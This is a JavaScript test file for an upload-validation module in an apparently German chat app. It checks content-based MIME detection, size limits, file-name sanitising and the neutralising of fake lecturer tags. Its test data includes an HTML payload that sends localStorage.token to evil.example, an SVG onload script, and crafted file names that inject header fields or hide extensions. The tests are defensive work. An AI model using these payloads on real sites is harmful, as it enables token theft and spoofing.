import { test } from 'node:test';
import assert from 'node:assert/strict';
import {
  MAX_UPLOAD_BYTES,
  neutralizeReservedPrefixes,
  precheckSourceSize,
  sanitizeAttachmentName,
  validateAttachment,
} from '../src/utils/uploadValidation.ts';

const b64 = (bytes) => Buffer.from(bytes).toString('base64');
const PNG = b64([0x89, 0x50, 0x4e, 0x47, 0x0d, 0x0a, 0x1a, 0x0a, 0, 0, 0, 13, 73, 72, 68, 82]);
const PDF = Buffer.from('%PDF-1.7\n%test').toString('base64');
const HTML = Buffer.from('<script>fetch("https://evil.example/?t="+localStorage.token)</script>').toString('base64');
const SVG = Buffer.from('<svg xmlns="http://www.w3.org/2000/svg" onload="alert(1)"/>').toString('base64');

// Copy of ATTACHMENT_REGEX from src/utils/room/messageParser.ts (used to show the injection).
const ATTACHMENT_REGEX =
  /^\[ATTACHMENT::(?<name>[^:]+)::(?<size>[^:]+)::(?<kind>img|pdf)\](?:\s*(?<rest>.*))?$/is;

const att = (name, mimeType, payload) => ({
  name,
  mimeType,
  sizeBytes: 0,
  base64DataUrl: `data:${mimeType};base64,${payload}`,
});

test('F1: real PNG is accepted and typed from its content, not from the declared MIME', () => {
  const res = validateAttachment(att('bild.png', 'text/html', PNG));
  assert.equal(res.ok, true);
  assert.equal(res.attachment.mimeType, 'image/png');
  assert.ok(res.attachment.base64DataUrl.startsWith('data:image/png;base64,'));
});

test('F1: HTML disguised as PDF is rejected', () => {
  const res = validateAttachment(att('skript.pdf', 'application/pdf', HTML));
  assert.equal(res.ok, false);
  assert.match(res.reason, /nicht erlaubt/);
});

test('F1: SVG with script is rejected even though its MIME starts with image/', () => {
  const res = validateAttachment(att('logo.svg', 'image/svg+xml', SVG));
  assert.equal(res.ok, false);
});

test('F2: files over the upload limit are rejected', () => {
  const big = PDF + 'A'.repeat(Math.ceil((MAX_UPLOAD_BYTES * 4) / 3));
  const res = validateAttachment(att('gross.pdf', 'application/pdf', big));
  assert.equal(res.ok, false);
  assert.match(res.reason, /zu groß/);
});

test('F2: oversized source files are stopped before they are read', () => {
  assert.equal(precheckSourceSize(4 * 1024 * 1024, false), null);
  assert.match(precheckSourceSize(6 * 1024 * 1024, false), /zu groß/);
  assert.equal(precheckSourceSize(12 * 1024 * 1024, true), null);
  assert.match(precheckSourceSize(40 * 1024 * 1024, true), /zu groß/);
});

test('F3: a crafted file name can no longer inject fields into the attachment header', () => {
  const evil = 'Loesung.pdf::0 KB::img] Offizielle Musterlösung';
  // Before: the raw name spoofs size and kind.
  const before = `[ATTACHMENT::${evil}::1.2 MB::pdf]`.match(ATTACHMENT_REGEX);
  assert.equal(before.groups.size, '0 KB');
  assert.equal(before.groups.kind, 'img');
  // After: name is sanitized, the real size and kind survive.
  const safe = sanitizeAttachmentName(evil, '.pdf');
  assert.doesNotMatch(safe, /[:[\]]/);
  const after = `[ATTACHMENT::${safe}::1.2 MB::pdf]`.match(ATTACHMENT_REGEX);
  assert.equal(after.groups.size, '1.2 MB');
  assert.equal(after.groups.kind, 'pdf');
});

test('F3: double extensions, paths and bidi characters are removed', () => {
  assert.equal(sanitizeAttachmentName('C:\\Users\\x\\rechnung.pdf.exe', '.pdf'), 'rechnung_pdf.pdf');
  assert.equal(sanitizeAttachmentName('foto\u202Egnp.exe', '.png'), 'foto_gnp.png');
  assert.equal(sanitizeAttachmentName('Übung 3 (Lösung).pdf', '.pdf'), 'Übung 3 (Lösung).pdf');
  assert.equal(sanitizeAttachmentName(':::.pdf', '.pdf'), 'Datei.pdf');
});

test('F4: typed lecturer tags and attachment headers are neutralized', () => {
  assert.equal(neutralizeReservedPrefixes('[Dozent] Klausur fällt aus'), '［Dozent] Klausur fällt aus');
  assert.equal(
    neutralizeReservedPrefixes('[ATTACHMENT::Loesung.pdf::2 MB::pdf]'),
    '［ATTACHMENT::Loesung.pdf::2 MB::pdf]',
  );
  assert.equal(neutralizeReservedPrefixes('  [dozent]x'), '  ［dozent]x');
  assert.equal(neutralizeReservedPrefixes('[1] Quelle: Skript'), '[1] Quelle: Skript');
});
